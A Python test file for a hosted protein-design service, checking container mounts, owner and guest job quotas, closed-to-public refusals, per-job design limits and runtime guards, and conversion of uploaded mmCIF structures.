    # ESM3 brought one back, because it looks its own files up by repo id and
    # cannot be handed a directory the way ESMFold can. The property worth
    # holding was never "no cache": it is that the cache the hub *writes* to is
    # inside this job's directory, while the weights it reads are a read-only
    # mount. Those are two different paths on purpose -- pointing the hub's home
    # at the mount makes a model that is present fail on a lock file.
    homes = [part.split("=", 1)[1] for part in command if part.startswith("HF_HOME=")]
    check("the Hugging Face cache the hub writes to is inside the job directory",
          all(home.startswith("/work/") for home in homes), str(homes))
    check("and the ESM3 weights it reads are a read-only mount of their own",
          ":/models/esm3:ro" in text and "PROTEINCAD_ESM3_HOME=/models/esm3" in text)
    check("so the hub is never asked to write into the weights mount",
          not any(home.startswith("/models/") for home in homes), str(homes))
    # The property is not how many writable mounts there are, it is where their
    # bytes end up: every one of them has to be backed by this job's own
    # directory, which is created for the run and deleted after it. The
    # schedule cache is mounted *at* a path inside the image -- so a model that
    # still writes beside its own source survives a read-only filesystem -- and
    # is sourced from the job directory like everything else.
    writable = [part for part in command if part.endswith(":rw")]
    check("everything writable is backed by the job directory",
          bool(writable) and all(part.startswith("/opt/proteincad/work/j1")
                                 for part in writable),
          str(writable))
    check("the job directory itself is mounted", "/opt/proteincad/work/j1:/work:rw" in text)
    check("nothing writable escapes it",
          not any(part.startswith(("/etc", "/usr", "/opt/models")) for part in writable),
          str(writable))
    check("the tmpfs is small, because the RAM is the model's",
          "/tmp:size=1g,mode=1777" in text)
    check("the image is the pinned one, named last before the argument",
          command[-2] == box.worker.image)
    # The host account is created with `useradd --system`, so its uid is below
    # 1000 and will never match the image's baked-in user. Writing the job's
    # own output then fails on permissions.
    import os as _os
    check("it runs as the user that owns the job directory",
          f"{_os.getuid()}:{_os.getgid()}" in text,
          "otherwise the container cannot write its own result")
    check("and carries a name for it, since there is no passwd entry",
          "USER=proteincad" in text and "LOGNAME=proteincad" in text)

section("the image has to be pinned")
for label, image, allowed in [
    ("a digest is fine", "1234.dkr.ecr.x.amazonaws.com/m@sha256:abc", True),
    ("a version tag is fine", "1234.dkr.ecr.x.amazonaws.com/m:2026-09-19", True),
    ("latest is refused", "1234.dkr.ecr.x.amazonaws.com/m:latest", False),
    ("nothing at all is refused", "", False),
]:
    try:
        sqs_worker.check_image(image)
        ok = allowed
    except SystemExit:
        ok = not allowed
    check(label, ok)

section("who the GPU bill belongs to")
#
# Two tiers of allowance. The agent is why: a person clicking Run submits a
# job every few minutes and an agent submits one whenever its loop decides
# to, and the GPU is the deployment owner's money either way. Everything
# below is about how much, and nothing else -- a guest's job runs the same
# model in the same container with the same checks.
TIERED = {"PROTEINCAD_OWNERS": "owner@example.com",
          "PROTEINCAD_DAILY_JOBS": "20",
          "PROTEINCAD_GLOBAL_DAILY_JOBS": "100",
          "PROTEINCAD_GUEST_DAILY_JOBS": "2",
          "PROTEINCAD_GUEST_GLOBAL_DAILY_JOBS": "3",
          # Out of the way, so what is measured here is the daily allowance
          # rather than the concurrency cap -- nothing in this harness ever
          # finishes a job, so every one of them stays open.
          "PROTEINCAD_CONCURRENT_JOBS": "50"}

with World(**TIERED) as world:
    def submit(user, email=None, verified=True):
        return world.call("POST", "/design", spec(), user=user, email=email,
                          verified=verified)["statusCode"]

    # The owner, by verified address.
    check("the owner gets the full allowance",
          all(submit("owner", "owner@example.com") == 200 for _ in range(4)))

    # A guest, by any other address.
    check("a guest gets two and then is refused",
          submit("guest-a", "a@example.com") == 200
          and submit("guest-a", "a@example.com") == 200)
    refused = world.call("POST", "/design", spec(), user="guest-a",
                         email="a@example.com")
    check("and told it is their own daily limit", refused["statusCode"] == 429
          and "your 2 jobs" in refused["json"]["error"], refused["json"]["error"][:60])

    # The guest pool is shared, so one keen stranger cannot spend the day.
    check("a second guest draws on the same pool",
          submit("guest-b", "b@example.com") == 200)
    pooled = world.call("POST", "/design", spec(), user="guest-c",
                        email="c@example.com")
    check("and the pool runs out before any single guest could",
          pooled["statusCode"] == 429 and "guest jobs" in pooled["json"]["error"],
          pooled["json"]["error"][:70])
    check("the refusal points somewhere useful rather than just saying no",
          "your own machine" in pooled["json"]["error"])

    # The owner is not inside the guest pool.
    check("the owner can still run with the guest pool empty",
          submit("owner", "owner@example.com") == 200)

section("and the ways an owner could be mistaken for a guest")
with World(**TIERED) as world:
    # An access token carries a sub and no email. That is the realistic
    # misconfiguration, and it must fail towards the smaller allowance.
    check("a token with no email claim is a guest",
          cloud_api.tier_of(_request_with(user="owner")) == "guest")
    check("an unverified address is a guest",
          cloud_api.tier_of(
              _request_with(user="owner", email="owner@example.com",
                            verified=False)) == "guest")
    check("the address is matched without case mattering",
          cloud_api.tier_of(
              _request_with(user="owner", email="OWNER@Example.com")) == "owner")
    # And it is visible rather than mysterious.
    listed = world.call("GET", "/jobs", user="guest-a", email="a@example.com",
                        function="api")["json"]["quota"]
    check("the panel is told which tier answered", listed["tier"] == "guest")
    check("with that tier's numbers, not the owner's", listed["daily"] == 2)
    check("and how much of the shared pool is left",
          listed["pool"] == 3 and "pool_used" in listed)

with World() as world:
    # No owner list: there is no "everyone else", so nothing changes for a
    # deployment that never configures this.
    check("with no owners configured everyone keeps one allowance",
          cloud_api.tier_of(_request_with(user="anyone")) == "owner")
    plain = world.call("GET", "/jobs", user="anyone", function="api")["json"]["quota"]
    check("and the panel does not claim a tier that does not exist",
          plain["tiered"] is False)

section("the GPU is closed to everyone but the owners")
#
# The shipped configuration: an owner list and no guest allowance at all. Not a
# small quota -- a guest told "you have used your 0 jobs, back at midnight" has
# been lied to -- but a refusal that says nobody is waiting on a reset, given
# before anything is counted, queued or started.
CLOSED = {"PROTEINCAD_OWNERS": "owner@example.com",
          "PROTEINCAD_DAILY_JOBS": "20",
          "PROTEINCAD_GLOBAL_DAILY_JOBS": "100",
          "PROTEINCAD_CONCURRENT_JOBS": "50"}     # and no guest variable at all

with World(**CLOSED) as world:
    guest = dict(user="stranger", email="stranger@example.com")

    def refused_by(method, path, body=None, **who):
        return world.call(method, path, body, **(who or guest))

    answer = refused_by("POST", "/design", spec())
    check("a stranger cannot send a design", answer["statusCode"] == 403,
          str(answer["statusCode"]))
    text = answer["json"]["error"]
    check("and is told why, in words that say it is not a limit that resets",
          "not open to the public yet" in text and "will not change by trying again" in text,
          text[:90])
    check("with what still works, and what to do instead",
          "still works" in text and "your own machine" in text and "your own OpenAI or Anthropic key" in text)
    check("it is a 403, not a 429 -- the agent waits on a 429 and gives up on a 403",
          answer["statusCode"] == 403)
    check("nothing was queued", not world.sqs.messages and not world.jobs_in_table())
    check("nothing was stored for it", not [k for k in world.s3.objects if k[1].startswith("specs/")])
    check("and no counter moved, global or the stranger's",
          world.counter("GLOBAL") == 0 and world.counter("USER#stranger") == 0)

    for path, body in (("/machine/start", {}),
                       ("/machine/start", {"type": "g6.xlarge"}),
                       ("/machine/start", {"type": "c7i.2xlarge"}),
                       ("/machine/retire", {}),
                       ("/machine/models/rfdiffusion", None)):
        got = refused_by("POST", path, body)
        check(f"a stranger cannot reach {path}"
              + (f" ({body['type']})" if body and body.get("type") else ""),
              got["statusCode"] == 403 and "not open to the public" in got["json"]["error"],
              f"{got['statusCode']} {got['json'].get('error', '')[:50]}")
    check("no machine was launched for them", not world.ec2.launched)
    check("and no start was charged to anybody",
          not [key for key in world.dynamo.items
               if key[1].startswith(("LAUNCHES#", "STARTS#"))],
          str([key for key in world.dynamo.items if key[1].startswith(("LAUNCHES#", "STARTS#"))]))

    # Said before it is tried, so the page can disable Run instead of offering a
    # button that is certain to be refused.
    seen = world.call("GET", "/jobs", user="stranger", email="stranger@example.com",
                      function="api")["json"]["quota"]
    check("the stranger's quota says the GPU is closed, in the server's own words",
          seen["closed"] is True and seen["notice"].startswith("Designing proteins on proteinCAD")
          and seen["tier"] == "guest", str(seen)[:120])
    check("and the numbers say zero, not a small number", seen["daily"] == 0)
    mine = world.call("GET", "/jobs", user="owner", email="owner@example.com",
                      function="api")["json"]["quota"]
    check("the owner's does not", mine["closed"] is False and "notice" not in mine
          and mine["tier"] == "owner")
    anon = world.call("GET", "/health", function="api")["json"]
    check("the signed-out page can be told before anyone makes an account to find out",
          anon["open_to_public"] is False)

    # The owner, exactly as before.
    check("the owner can still send a design",
          world.call("POST", "/design", spec(), user="owner",
                     email="owner@example.com")["statusCode"] == 200)
    check("and start a machine",
          world.call("POST", "/machine/start", {}, user="owner",
                     email="owner@example.com")["statusCode"] == 200)
    check("and the stranger still cannot ride on the machine the owner started",
          refused_by("POST", "/machine/models/rfdiffusion")["statusCode"] == 403)
    check("or retire it", refused_by("POST", "/machine/retire", {})["statusCode"] == 403)

    # The ways a stranger could look like the owner. All fail shut, as before.
    check("a token with no email is closed out too",
          world.call("POST", "/design", spec(), user="owner")["statusCode"] == 403)
    check("an unverified address that is on the list is closed out",
          world.call("POST", "/design", spec(), user="owner", email="owner@example.com",
                     verified=False)["statusCode"] == 403)
    check("an address that only resembles the owner's is closed out",
          world.call("POST", "/design", spec(), user="x",
                     email="owner@example.com.evil.test")["statusCode"] == 403
          and world.call("POST", "/design", spec(), user="x",
                         email="xowner@example.com")["statusCode"] == 403)

    # Free routes stay free: reading what is on offer and checking a spec spends
    # nothing, and a stranger can do both.
    check("a stranger can still read what could be run",
          world.call("GET", "/design/options", function="api", **guest)["statusCode"] == 200)

for broken in ("", "x", "-3", "0"):
    with World(PROTEINCAD_OWNERS="owner@example.com",
               PROTEINCAD_GUEST_DAILY_JOBS=broken) as world:
        check(f"a guest allowance of {broken!r} is closed, not open",
              world.call("POST", "/design", spec(), user="g", email="g@example.com")
              ["statusCode"] == 403)

with World(PROTEINCAD_OWNERS="owner@example.com", PROTEINCAD_GUEST_DAILY_JOBS="1",
           PROTEINCAD_GUEST_GLOBAL_DAILY_JOBS="1", PROTEINCAD_CONCURRENT_JOBS="50") as world:
    check("raising the number opens it again, with the old quota code behind it",
          world.call("POST", "/design", spec(), user="g", email="g@example.com")
          ["statusCode"] == 200)
    check("and the quota says it is open",
          world.call("GET", "/jobs", user="g", email="g@example.com",
                     function="api")["json"]["quota"]["closed"] is False)
    check("and the signed-out page is told so",
          world.call("GET", "/health", function="api")["json"]["open_to_public"] is True)

with World() as world:
    check("with no owner list there is no guest, so nobody is shut out -- and the page "
          "says the deployment is open, since it is",
          world.call("POST", "/design", spec(), user="anyone",
                     email="anyone@example.com")["statusCode"] == 200
          and world.call("GET", "/health", function="api")["json"]["open_to_public"] is True)

section("an owner with no personal cap")
#
# Twenty jobs a day and two at a time stopped an agent from finishing an
# experiment. The cap is lifted for the owner and for nobody else, and only when
# the deployment says `off` in so many words. What stays is as much the point as
# what goes: the two deployment-wide caps (the ceiling on the bill if an agent
# loops), the closed door for strangers, and the caps on the waker, which is a
# loop and not a person.
#
# Small numbers, so that "no cap" is visible: three a day, one at a time, one
# machine start, against which eight jobs and four starts are plainly not capped.
OWNER_CAPPED = {"PROTEINCAD_OWNERS": "owner@example.com", "PROTEINCAD_DAILY_JOBS": "3",
                "PROTEINCAD_CONCURRENT_JOBS": "1", "PROTEINCAD_MACHINE_STARTS": "1",
                "PROTEINCAD_GLOBAL_DAILY_JOBS": "40"}
OWNER_FREE = {**OWNER_CAPPED, "PROTEINCAD_OWNER_QUOTAS": "off"}
ME = dict(user="owner", email="owner@example.com")


def sent(world, count, **who):
    return [world.call("POST", "/design", spec(), **(who or ME))["statusCode"]
            for _ in range(count)]


with World(**OWNER_CAPPED) as world:
    check("with the switch unset the owner is held to one at a time, as before",
          sent(world, 3) == [200, 429, 429])
with World(**{**OWNER_CAPPED, "PROTEINCAD_CONCURRENT_JOBS": "50"}) as world:
    got = sent(world, 4)
    check("and to its jobs a day", got == [200, 200, 200, 429], str(got))
    check("with the old words", "used your 3 jobs" in world.call(
        "POST", "/design", spec(), **ME)["json"]["error"])

with World(**OWNER_FREE) as world:
    got = sent(world, 8)
    check("switched off, the owner sends eight jobs past a cap of three a day and one at a time",
          got == [200] * 8, str(got))
    check("and the tally is still kept, so the page can say how many today",
          world.counter("USER#owner") == 8, str(world.counter("USER#owner")))
    mine = world.call("GET", "/jobs", function="api", **ME)["json"]["quota"]
    check("the quota says unlimited, and gives no number to do arithmetic on",
          mine["unlimited"] is True and mine["daily"] is None
          and mine["concurrent"] is None and mine["starts"] is None and mine["used"] == 8,
          str(mine)[:160])
    check("and still says who it is", mine["tier"] == "owner" and mine["closed"] is False)
    for _ in range(4):
        world.machine_is("gone")
        got = world.call("POST", "/machine/start", {}, **ME)
    check("four machine starts in a day are four, past a cap of one",
          got["statusCode"] == 200 and len(world.ec2.launched) >= 4, str(len(world.ec2.launched)))
    check("each one is still tallied", world.counter("USER#owner", "STARTS") >= 4)

# What the switch does not lift.
with World(**{**OWNER_FREE, "PROTEINCAD_GLOBAL_DAILY_JOBS": "5"}) as world:
    got = sent(world, 7)
    check("the deployment-wide job cap still stops an owner who has no personal one",
          got == [200] * 5 + [429, 429], str(got))
    check("and says it is for everyone together",
          "everyone together" in world.call("POST", "/design", spec(), **ME)["json"]["error"])
with World(**{**OWNER_FREE, "PROTEINCAD_GLOBAL_DAILY_LAUNCHES": "2"}) as world:
    codes = []
    for _ in range(3):
        world.machine_is("gone")
        codes.append(world.call("POST", "/machine/start", {}, **ME)["statusCode"])
    check("the deployment-wide launch cap still stops the third start", codes == [200, 200, 429],
          str(codes))

with World(**OWNER_FREE) as world:
    stranger = dict(user="stranger", email="stranger@example.com")
    check("a stranger is still shut out, switch or no switch",
          world.call("POST", "/design", spec(), **stranger)["statusCode"] == 403
          and world.call("POST", "/machine/start", {}, **stranger)["statusCode"] == 403)
    check("so is a token with no email, and an unverified owner address",
          world.call("POST", "/design", spec(), user="owner")["statusCode"] == 403
          and world.call("POST", "/design", spec(), verified=False, **ME)["statusCode"] == 403)
    check("nothing was counted for any of them",
          world.counter("USER#stranger") == 0 and world.counter("GLOBAL") == 0)

# A guest on a deployment that has opened the GPU again keeps every cap, and the
# job path's machine start is charged to the guest and capped as the guest's --
# the tier has to be carried from the route to the start, or this is the bug.
OPEN_TO_GUESTS = {**OWNER_FREE, "PROTEINCAD_GUEST_DAILY_JOBS": "2",
                  "PROTEINCAD_GUEST_GLOBAL_DAILY_JOBS": "10"}
with World(**OPEN_TO_GUESTS) as world:
    guest_one = dict(user="g1", email="g1@example.com")
    got = sent(world, 3, **guest_one)
    check("a guest with the switch off for owners is still held to one at a time",
          got == [200, 429, 429], str(got))
with World(**{**OPEN_TO_GUESTS, "PROTEINCAD_CONCURRENT_JOBS": "50"}) as world:
    got = sent(world, 3, **dict(user="g1", email="g1@example.com"))
    check("and to the guest's own jobs a day", got == [200, 200, 429], str(got))
with World(**{**OPEN_TO_GUESTS, "PROTEINCAD_CONCURRENT_JOBS": "50"}) as world:
    guest_one = dict(user="g1", email="g1@example.com")
    sent(world, 1, **guest_one)
    world.machine_is("gone")
    sent(world, 1, **guest_one)
    check("a guest's second machine start in a day is refused by the guest's cap of one, "
          "not waved through as an owner's", len(world.ec2.launched) == 1
          and world.counter("USER#g1", "STARTS") == 1,
          f"{len(world.ec2.launched)} launched, {world.counter('USER#g1', 'STARTS')} charged")

# The waker is a loop. Today's boto3 fault is the reason a loop keeps its cap: a
# machine that reads as dead while a job waits is restarted every five minutes.
with World(**OWNER_FREE) as world:
    sent(world, 1)                       # a job on the queue, a machine launched for it
    first = len(world.ec2.launched)
    world.machine_is("gone")
    cloud_api.waker({})
    world.machine_is("gone")
    cloud_api.waker({})
    world.machine_is("gone")
    cloud_api.waker({})
    check("the waker is held to its own cap of one start a day even when owners have none",
          world.counter("USER#waker", "STARTS") == 1
          and len(world.ec2.launched) == first + 1,
          f"charged {world.counter('USER#waker', 'STARTS')}, launched {len(world.ec2.launched) - first} more")

# Every way of not saying `off` keeps the caps. A typo costs an agent a refusal;
# it must never cost a bill.
for value in ("on", "", "false", "0", "no", "disabled", "of", "offf", "off please", "none"):
    with World(**{**OWNER_CAPPED, "PROTEINCAD_OWNER_QUOTAS": value}) as world:
        got = sent(world, 2)
        check(f"OWNER_QUOTAS={value!r} keeps the caps", got == [200, 429], str(got))
for value in ("off", "OFF", " off ", "Off"):
    with World(**{**OWNER_CAPPED, "PROTEINCAD_OWNER_QUOTAS": value}) as world:
        check(f"OWNER_QUOTAS={value!r} lifts them", sent(world, 3) == [200, 200, 200])

# With no owner list everybody is an owner -- see tier_of -- and a deployment
# with open sign-up must not turn that into an uncapped GPU for strangers.
with World(PROTEINCAD_OWNER_QUOTAS="off", PROTEINCAD_CONCURRENT_JOBS="50") as world:
    got = sent(world, 4, user="anyone", email="anyone@example.com")
    check("the switch does nothing at all with no owner list", got == [200, 200, 200, 429],
          str(got))
    check("and the quota does not claim to be unlimited",
          world.call("GET", "/jobs", function="api", user="anyone",
                     email="anyone@example.com")["json"]["quota"]["unlimited"] is False)

section("how many designs one job may ask for")
#
# Eight was a guess made while the site was open to anyone, kept as "bounds the
# damage". The thing that actually bounds a job is the worker's one-hour wall, which
# returns nothing when it hits it, so the owner's count is lifted and the wall is
# what refuses: before a card is started, by the same function the agent uses.
def total_for(world, designs, who=None, **more):
    """The `total` the queued job was given, or the status that refused it."""
    answer = world.call("POST", "/design", spec(run={"numDesigns": designs}, **more),
                        **(who or ME))
    if answer["statusCode"] != 200:
        return answer["statusCode"]
    return answer["json"]["total"]


# Short designs, so that the count is what is being tested and not the clock: at 30
# residues an hour holds 67 designs, so the ceiling of 64 is what binds. At 60 it
# holds 60, and the wall binds first -- see the end of this section.
SHORT = {"binder": {"contigs": "", "lengthMin": 30, "lengthMax": 30}}
with World(**OWNER_CAPPED) as world:
    check("an owner who still has personal caps gets the public eight",
          total_for(world, 30) == 8)
with World(**OWNER_FREE) as world:
    check("an owner with none can ask for thirty, and gets thirty", total_for(world, 30) == 30)
    check("and the ceiling is sixty-four, so a typo cannot ask for five thousand",
          total_for(world, 5000, **SHORT) == 64)
    mine = world.call("GET", "/predict/options", function="api", **ME)["json"]
    check("the prediction catalogue tells that owner the same number",
          mine.get("max_samples") == 64, str(mine.get("max_samples")))
with World(**{**OWNER_FREE, "PROTEINCAD_OWNER_MAX_DESIGNS": "40"}) as world:
    check("the ceiling is a setting", total_for(world, 5000, **SHORT) == 40)
with World(**{**OWNER_FREE, "PROTEINCAD_OWNER_MAX_DESIGNS": "3"}) as world:
    check("and never lower than what a guest gets, whatever it says",
          total_for(world, 5000, **SHORT) == 8)
with World(**{**OWNER_FREE, "PROTEINCAD_OWNER_MAX_DESIGNS": "lots"}) as world:
    check("a ceiling that is not a number falls back to sixty-four rather than failing the job",
          total_for(world, 5000, **SHORT) == 64)
with World(PROTEINCAD_OWNER_QUOTAS="off", PROTEINCAD_CONCURRENT_JOBS="50") as world:
    check("with no owner list there is no owner, and nobody gets more than eight",
          total_for(world, 30, dict(user="anyone", email="anyone@example.com")) == 8)
with World(**{**OPEN_TO_GUESTS, "PROTEINCAD_CONCURRENT_JOBS": "50"}) as world:
    check("a guest on a deployment that has reopened the GPU is still held to eight, "
          "or the tier is not reaching the cap",
          total_for(world, 30, dict(user="g1", email="g1@example.com")) == 8)
    check("while the owner on the same deployment is not", total_for(world, 30) == 30)
with World(**{**OWNER_FREE, "PROTEINCAD_MAX_DESIGNS": "4"}) as world:
    check("the public number is still the public number: four, where it is set to four",
          total_for(world, 30, dict(user="x", email="x@example.com")) == 403
          and total_for(world, 30) == 30)

with World(**OWNER_FREE) as world:
    typo = world.call("POST", "/design", spec(run={"numDesigns": 5000}), **ME)
    words = typo["json"].get("error", "")
    check("at 60 residues the wall comes before the ceiling: a typo is refused, "
          "with the count that fits, and not queued as an hour that returns nothing",
          typo["statusCode"] == 400 and "60 designs at this size" in words, words[:200])

with World(**OWNER_FREE) as world:
    # A caller that forgets to say who is asking gets the smaller allowance. Nothing
    # in the file relies on the default any more, which is exactly why it needs a
    # test of its own: it is the part that has to fail small.
    check("clean_spec called with no tier gives the public count, not the owner's",
          cloud_api.clean_spec(spec(run={"numDesigns": 30}))["run"]["numDesigns"] == 8)
    check("and with the owner's tier gives the owner's",
          cloud_api.clean_spec(spec(run={"numDesigns": 30}),
                               cloud_api.OWNER)["run"]["numDesigns"] == 30)
import ast as _ast
_tree = _ast.parse(Path(cloud_api.__file__).read_text())
_calls = [node for node in _ast.walk(_tree)
          if isinstance(node, _ast.Call) and isinstance(node.func, _ast.Name)
          and node.func.id == "clean_spec"]
check("every call to clean_spec in the API says whose tier it is, so none quietly gets the default",
      len(_calls) >= 10 and all(len(c.args) >= 2 or any(k.arg == "tier" for k in c.keywords)
                                for c in _calls),
      f"{len(_calls)} calls, {sum(1 for c in _calls if len(c.args) < 2 and not c.keywords)} without a tier")

# The wall. A length that is nothing like a guess: the 720-residue job that burned an
# hour on 17 Oct is the calibration, so six of them are 126 minutes by the same sum
# the agent has always used.
LONG = {"binder": {"contigs": "", "lengthMin": 720, "lengthMax": 720}}
with World(**OWNER_FREE) as world:
    refused = world.call("POST", "/design", spec(run={"numDesigns": 6}, **LONG), **ME)
    words = refused["json"].get("error", "")
    check("six designs of 720 residues are refused before anything is queued",
          refused["statusCode"] == 400 and "cannot finish" in words, words[:120])
    check("in the agent's own words: the arithmetic, the wall and what fits",
          "126 minutes" in words and "60 minutes" in words and "2 designs at this size" in words,
          words[:240])
    check("and nothing was counted, queued or started for it",
          world.counter("USER#owner") == 0 and not world.jobs_in_table()
          and not world.ec2.launched)
    check("two of them fit, and are accepted",
          total_for(world, 2, **LONG) == 2)
    dry = world.call("POST", "/design/validate", spec(run={"numDesigns": 6}, **LONG),
                     function="api", **ME)["json"]
    check("the free dry run says the same, as a refusal and not an error",
          dry.get("accepted") is False and "cannot finish" in dry.get("error", ""), str(dry)[:140])
    check("a hand-written contig is left alone, as the agent leaves it",
          total_for(world, 6, binder={"contigs": "A1-75/0 60-80", "lengthMin": 900,
                                      "lengthMax": 900}) == 6)
with World(**{**OWNER_CAPPED, "PROTEINCAD_CONCURRENT_JOBS": "9"}) as world:
    check("a guest-sized count is refused for time as well: the guard is not a privilege",
          total_for(world, 6, **LONG) == 400)
with World(**{**OWNER_FREE, "PROTEINCAD_JOB_TIMEOUT": "7200"}) as world:
    check("a longer wall is believed: five of them are 105 minutes and fit in two hours",
          total_for(world, 5, **LONG) == 5)
with World(**OWNER_FREE) as world:
    check("and are refused at the default hour", total_for(world, 5, **LONG) == 400)

# A route that spends has to pass the caller's tier on, or this whole section is
# decoration: a new route written next year that calls `queue()` with its default
# tier would be open to everybody. So the rule is checked in the source, by shape.
section("every route that can spend asks which tier is calling")
import ast as _ast
_source = (ROOT / "proteincad" / "cloud_api.py").read_text()
_tree = _ast.parse(_source)
_missing = []
_checked = []
for node in _tree.body:
    if not isinstance(node, _ast.FunctionDef):
        continue
    for deco in node.decorator_list:
        if (isinstance(deco, _ast.Call) and isinstance(deco.func, _ast.Attribute)
                and deco.func.attr == "route"
                and isinstance(deco.func.value, _ast.Name) and deco.func.value.id == "SUBMIT"):
            method, path = (a.value for a in deco.args[:2])
            _checked.append(f"{method} {path}")
            body = _ast.get_source_segment(_source, node)
            if "tier_of(request)" not in body:
                _missing.append(f"{method} {path}")
check("the submit function has routes to check", len(_checked) >= 10, str(len(_checked)))
check("every one of them reads the caller's tier", not _missing, ", ".join(_missing))

section("a guest slot is handed back when the job is not taken")
with World(**TIERED) as world:
    world.sqs.fail = True
    before = world.call("GET", "/jobs", user="guest-a", email="a@example.com",
                        function="api")["json"]["quota"]
    world.call("POST", "/design", spec(), user="guest-a", email="a@example.com")
    after = world.call("GET", "/jobs", user="guest-a", email="a@example.com",
                       function="api")["json"]["quota"]
    check("a job that could not be queued costs the guest nothing",
          after["used"] == before["used"], f"{before['used']} then {after['used']}")
    check("and gives the shared pool its slot back too",
          after["pool_used"] == before["pool_used"],
          f"{before['pool_used']} then {after['pool_used']}")

section("the routes the browser agent needs")
#
# The hosted agent runs in the page, so these three are the difference
# between it being able to finish a design and only being able to start one.
# All three existed on a laptop and none of them existed out here.
with World() as world:
    # A free dry run, which is what `build_spec` is.
    good = world.call("POST", "/design/validate", spec(), function="api")
    check("a spec can be checked without running it", good["statusCode"] == 200)
    check("and it comes back accepted", good["json"]["accepted"] is True)
    check("with the runner decided here, not by the caller",
          good["json"]["spec"]["model"] == "ec2")

    bad = world.call("POST", "/design/validate", spec(mode="nonsense"), function="api")
    check("a bad spec is an answer, not an error",
          bad["statusCode"] == 200 and bad["json"]["accepted"] is False,
          str(bad["statusCode"]))
    check("and it says what was wrong", bool(bad["json"].get("error")),
          str(bad["json"].get("error"))[:60])

    # A dry run must not cost a job, or nobody will dry-run anything.
    before = world.call("GET", "/jobs", function="api")["json"]["jobs"]
    for _ in range(3):
        world.call("POST", "/design/validate", spec(), function="api")
    after = world.call("GET", "/jobs", function="api")["json"]["jobs"]
    check("checking a spec queues nothing and spends no quota",
          len(before) == len(after), f"{len(before)} then {len(after)}")

    # The escape hatch is refused here too, not only on the submit path.
    extra = world.call("POST", "/design/validate",
                       spec(run={"extra": "inference.foo=1"}), function="api")
    check("and a free-form Hydra override is refused by the check as well",
          extra["json"]["accepted"] is False)

section("sequencing a structure the caller built")
with World() as world:
    ring = Path("data/agents/345cad555c8642f3/files/"
                "c4_rotor_repacked_backbone.pdb").read_text()
    answer = world.call("POST", "/fold", {
        "pdb": ring, "name": "c4.pdb", "chains": ["A", "B", "C", "D"],
        "settings": {"tied": True, "numDesigns": 8, "foldTop": 2},
    }, function="submit")
    check("an all-designed oligomer is accepted with no target at all",
          answer["statusCode"] == 200, str(answer["json"])[:90])
    queued = answer["json"]
    check("it is queued like any other GPU job", queued["status"] == "queued")
    check("all four chains are the ones being designed",
          queued["designing"] == ["A", "B", "C", "D"], str(queued["designing"]))
    check("and they are tied, so the ring is one gene",
          [sorted(g) for g in queued["tiedGroups"]][:1] == [["A", "B", "C", "D"]]
          or sorted(queued["tiedChains"]) == ["A", "B", "C", "D"],
          f"groups {queued['tiedGroups']}, chains {queued['tiedChains']}")

    # It costs a job, because it costs a GPU.
    used = world.call("GET", "/jobs", function="api")["json"]["jobs"]
    check("it counts against the daily allowance", len(used) == 1)
    check("the read function cannot reach it",
          world.call("POST", "/fold", {"pdb": ring}, function="api")["statusCode"] == 404)
    check("and a structure that is not one is refused",
          world.call("POST", "/fold", {"pdb": "not a pdb"},
                     function="submit")["statusCode"] == 400)

    # 21 Dec 2026: 4HHB.cif was queued as if it were a PDB file. The API says it
    # reads .cif, and every line of an mmCIF atom loop begins ATOM, so nothing
    # objected; the GPU took the first letter of each residue's name for its chain
    # and failed with `no usable binder chain (asked for A; it holds A, C, G, H, L,
    # M, P, S, T, V)`. What reaches the worker is now the PDB the file describes.
    import cif_text
    from proteincad.colab_worker import alpha_carbons, atom_lines
    calmodulin = Path("tools/fixtures/calmodulin-1cll.pdb").read_text()
    as_cif = cif_text.pdb_to_cif(calmodulin, "1CLL", label_of={"A": "X"})
    jobs_before = len(world.jobs_in_table())
    sent = world.call("POST", "/fold", {
        "pdb": as_cif, "name": "1CLL.cif", "chains": ["A"],
        "settings": {"sequencer": "ligandmpnn", "numDesigns": 1},
    }, function="submit")
    check("a .cif is accepted and designs the chain asked for",
          sent["statusCode"] == 200 and sent["json"]["designing"] == ["A"],
          str(sent["json"])[:90])
    reached = json.loads(world.s3.objects[
        ("proteincad-data", f"specs/{sent['json']['id']}.json")])
    seen = reached["complex"]["pdb"]
    check("what is stored for the worker is fixed-column PDB, with no mmCIF left in it",
          "_atom_site" not in seen and "loop_" not in seen)
    wanted_ca = len(alpha_carbons(l for l in atom_lines(calmodulin)
                                  if l[21] == "A" and l[16] in " A1"))
    check("and chain A in it has the alpha carbons the worker looks for",
          wanted_ca > 100 and len(alpha_carbons(
              l for l in atom_lines(seen) if l[21] == "A")) == wanted_ca,
          f"{len(alpha_carbons(l for l in atom_lines(seen) if l[21] == 'A'))} of {wanted_ca}")
    check("and it counted as one job", len(world.jobs_in_table()) == jobs_before + 1)

    # The same atoms with the header cut off are what the worker used to be handed:
    # rows that begin with the PDB marker, which is why nothing before it objected.
    rows_only = "\n".join(l.replace("ATOM ", "ATOM  ", 1) for l in as_cif.splitlines()
                          if l.startswith(("ATOM", "HETATM")))
    check("(and those rows do carry the marker the route looks for)",
          rows_only.startswith("ATOM  "))
    jobs_before, objects_before = len(world.jobs_in_table()), len(world.s3.objects)
    cut = world.call("POST", "/fold", {"pdb": rows_only, "name": "1CLL.cif", "chains": ["A"]},
                     function="submit")
    check("atom rows with no header are refused, with the reason",
          cut["statusCode"] == 400 and "columns 31-54" in cut["json"].get("error", ""),
          str(cut["json"])[:100])
    check("and nothing was queued or stored for them",
          len(world.jobs_in_table()) == jobs_before and len(world.s3.objects) == objects_before)

section("scoring a site on the hosted deployment")
with World() as world:
    scored = Path("tools/fixtures/1ubq.pdb").read_text()

    free = world.call("GET", "/placer/options", function="api")
    check("the catalogue is on the read function, free of the job allowance",
          free["statusCode"] == 200, str(free["statusCode"]))
    check("and it says where the hosted cap is, so the panel can stop there",
          isinstance(free["json"].get("max_samples"), int),
          str(free["json"].get("max_samples")))

    answer = world.call("POST", "/placer", {
        "pdb": scored, "name": "design.pdb",
        "site": {"targetRes": "A-45"},
        "settings": {"samples": 40, "keep": 3},
    }, function="submit")
    check("a structure the caller brought is accepted",
          answer["statusCode"] == 200, str(answer["json"])[:110])
    queued = answer["json"]
    check("it is queued like any other GPU job", queued["status"] == "queued")
    check("and reports where it looked, so one ensemble is comparable with another",
          queued["site"] == {"targetRes": "A-45"} and queued["samples"] == 40,
          f"{queued.get('site')} / {queued.get('samples')}")
    check("it counts against the daily allowance",
          len(world.call("GET", "/jobs", function="api")["json"]["jobs"]) == 1)
    check("the read function cannot reach it",
          world.call("POST", "/placer", {"pdb": scored},
                     function="api")["statusCode"] == 404)
